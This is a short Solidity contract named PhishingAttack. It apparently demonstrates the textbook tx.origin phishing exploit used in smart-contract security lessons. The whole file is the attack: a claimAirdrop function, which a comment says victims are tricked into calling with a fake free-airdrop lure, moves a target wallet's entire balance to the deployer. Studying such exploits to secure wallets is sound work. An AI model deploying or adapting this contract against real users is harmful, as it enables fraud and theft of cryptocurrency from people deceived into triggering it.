// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IWallet {
    function transferTo(address payable to, uint256 amount) external;
}

contract PhishingAttack {
    IWallet public wallet;
    address payable public attacker;

    constructor(address walletAddress) {
        wallet = IWallet(walletAddress);
        attacker = payable(msg.sender);
    }

    // The victim is tricked into calling this ("claim your free airdrop!")
    function claimAirdrop() external {
        wallet.transferTo(attacker, address(wallet).balance);
    }
}
